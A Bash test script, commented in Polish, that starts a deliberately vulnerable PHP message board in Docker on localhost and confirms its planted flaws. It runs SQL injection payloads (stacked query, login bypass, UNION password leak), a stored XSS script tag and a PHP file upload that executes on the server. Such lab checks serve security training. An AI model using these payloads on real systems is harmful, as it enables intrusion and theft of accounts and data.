#!/usr/bin/env bash
# Stawia środowisko od zera i sprawdza trzy rzeczy na "Tablicy":
#   - SQL Injection przy zakładaniu konta (stacked query),
#   - Stored XSS w treści wpisu,
#   - wgranie i wykonanie pliku PHP przez załącznik (php2shell).
set -u

BASE="http://localhost:8080"
JAR="$(mktemp)"
PASS=0; FAIL=0

say() { printf '\n\033[1m== %s ==\033[0m\n' "$1"; }
ok()  { printf '  \033[32mOK\033[0m   %s\n' "$1"; PASS=$((PASS+1)); }
bad() { printf '  \033[31mFAIL\033[0m %s\n' "$1"; FAIL=$((FAIL+1)); }

say "Czysty start środowiska"
docker compose down -v >/dev/null 2>&1
docker compose up -d --build >/dev/null 2>&1 || { echo "docker compose nie wystartował"; exit 1; }

say "Czekam aż aplikacja i baza będą gotowe"
ready=0
for i in $(seq 1 60); do
  if curl -s "$BASE/index.php" 2>/dev/null | grep -q "Witajcie na Tablicy"; then ready=1; break; fi
  sleep 2
done
[ "$ready" = 1 ] && ok "Aplikacja + baza gotowe" || bad "Aplikacja nie wstała w czasie"

say "1) SQL Injection przy zakładaniu konta (stacked query)"
# Nazwa użytkownika zamyka INSERT i dokleja drugie zapytanie, które tworzy
# dodatkowe konto 'wstrzyk'. Potem logujemy się na nie -> dowód, że SQL się wykonał.
INJ="z', 'p'); INSERT INTO users (username, password) VALUES ('wstrzyk', 'tajne'); -- "
curl -s "$BASE/register.php" --data-urlencode "username=$INJ" --data-urlencode "password=p" -o /dev/null
resp="$(curl -s "$BASE/login.php" --data-urlencode "username=wstrzyk" --data-urlencode "password=tajne")"
if echo "$resp" | grep -q "Zalogowano jako: wstrzyk"; then
  ok "Doklejony INSERT utworzył konto 'wstrzyk' — SQL Injection działa"
else
  bad "Stacked query nie utworzyło konta"
fi

say "1b) SQL Injection — obejście logowania"
resp="$(curl -s "$BASE/login.php" --data-urlencode "username=admin' -- " --data-urlencode "password=x")"
if echo "$resp" | grep -q "Zalogowano jako: admin"; then
  ok "Logowanie jako admin bez hasła (admin' -- )"
else
  bad "Obejście logowania nie zadziałało"
fi

say "1c) SQL Injection — wyciek haseł przez UNION"
resp="$(curl -s "$BASE/login.php" --data-urlencode "username=x' UNION SELECT password FROM users -- " --data-urlencode "password=a")"
if echo "$resp" | grep -q "admin123"; then
  ok "UNION SELECT wyciekł hasła (widać admin123) — x' UNION SELECT password FROM users --"
else
  bad "UNION SELECT nie wyciekł haseł"
fi

say "Logowanie do dalszych testów (admin/admin123)"
curl -s -c "$JAR" "$BASE/login.php" --data-urlencode "username=admin" --data-urlencode "password=admin123" -o /dev/null
if curl -s -b "$JAR" "$BASE/index.php" | grep -q "Wyloguj"; then
  ok "Zalogowano jako admin (sesja działa)"
else
  bad "Logowanie nie powiodło się"
fi

say "2) Stored XSS w treści wpisu"
curl -s -b "$JAR" "$BASE/index.php" --data-urlencode "body=<script>alert(1337)</script>" -o /dev/null
resp="$(curl -s "$BASE/index.php")"
if echo "$resp" | grep -qF "<script>alert(1337)</script>"; then
  ok "Wpis z <script> wyświetla się bez kodowania (Stored XSS)"
else
  bad "Payload XSS nie został zapisany/wyświetlony"
fi

say "3) Upload pliku PHP przez załącznik (php2shell)"
TMP="$(mktemp -d)"; TOKEN="RCE_$RANDOM$RANDOM"
printf '<?php echo "%s="; echo 6*7; ?>' "$TOKEN" > "$TMP/poc.php"
curl -s -b "$JAR" "$BASE/index.php" -F "body=załącznik" -F "attachment=@$TMP/poc.php" -o /dev/null
resp="$(curl -s "$BASE/uploads/poc.php")"
if echo "$resp" | grep -q "${TOKEN}=42"; then
  ok "Serwer wykonał wgrany kod PHP (${TOKEN}=42) — upload prowadzi do RCE"
else
  bad "Wgrany PHP nie został wykonany"
fi
rm -rf "$TMP"; rm -f src/uploads/poc.php 2>/dev/null

say "Sprzątanie ładunków wstrzykniętych przez testy"
# Stored XSS i konto z SQLi zostają w bazie, więc kasujemy je, żeby tablica
# nie odpalała alert(1337) przy każdym wejściu i była czysta po testach.
docker compose exec -T db mariadb -uroot -proot vuln \
  -e "DELETE FROM posts WHERE body LIKE '%<script>%' OR attachment LIKE '%poc.php%'; DELETE FROM users WHERE username IN ('wstrzyk','z');" >/dev/null 2>&1
printf '  tablica wyczyszczona z danych testowych\n'

rm -f "$JAR"
say "Podsumowanie"
printf '  Zaliczone: \033[32m%s\033[0m   Niezaliczone: \033[31m%s\033[0m\n' "$PASS" "$FAIL"
[ "$FAIL" -eq 0 ] && exit 0 || exit 1
